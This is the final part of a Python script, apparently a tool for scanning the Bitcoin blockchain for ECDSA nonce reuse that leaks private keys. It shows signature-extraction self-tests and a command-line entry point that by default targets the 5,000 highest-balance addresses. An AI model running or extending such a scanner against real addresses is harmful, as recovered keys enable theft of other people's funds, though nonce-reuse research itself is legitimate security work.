    assert (rec["r"], rec["s"]) == (exp_r, exp_s), "提取的 r,s 与签名不一致"
    assert rec["z"] == tx2.sighash_legacy(0, prev_script, SIGHASH_ALL), "z 不一致"
    assert rec["sighash_type"] == SIGHASH_ALL
    print("[OK] 6. P2PKH 交易签名提取（r/s/z 与签名时一致）")

    print("== selftest 全部通过 ==")


# ----------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser(
        description="比特币链上签名情报管线（教学/研究）：检测重复 nonce 私钥泄漏")
    ap.add_argument("--top", type=int, default=5000,
                    help="扫 dump.tsv.gz 中余额最高的 N 个地址（默认 5000）")
    ap.add_argument("--addresses", help="地址文件（每行一个），与 --top 二选一")
    ap.add_argument("--max-txs", type=int, default=200,
                    help="每地址最多处理的交易数（默认 200，防交易所冷钱包拖死）")
    ap.add_argument("--report-interval", type=float, default=60,
                    help="进度打印/状态落盘间隔秒数（默认 60）")
    ap.add_argument("--save-sigs", action="store_true",
                    help="把提取的签名落 sighunt_sigs.tsv")
    ap.add_argument("--selftest", action="store_true", help="离线自检（禁网络）")
    args = ap.parse_args()

    if args.selftest:
        selftest()
        return
    disable_console_quickedit()
    run_scan(args)


if __name__ == "__main__":
    main()
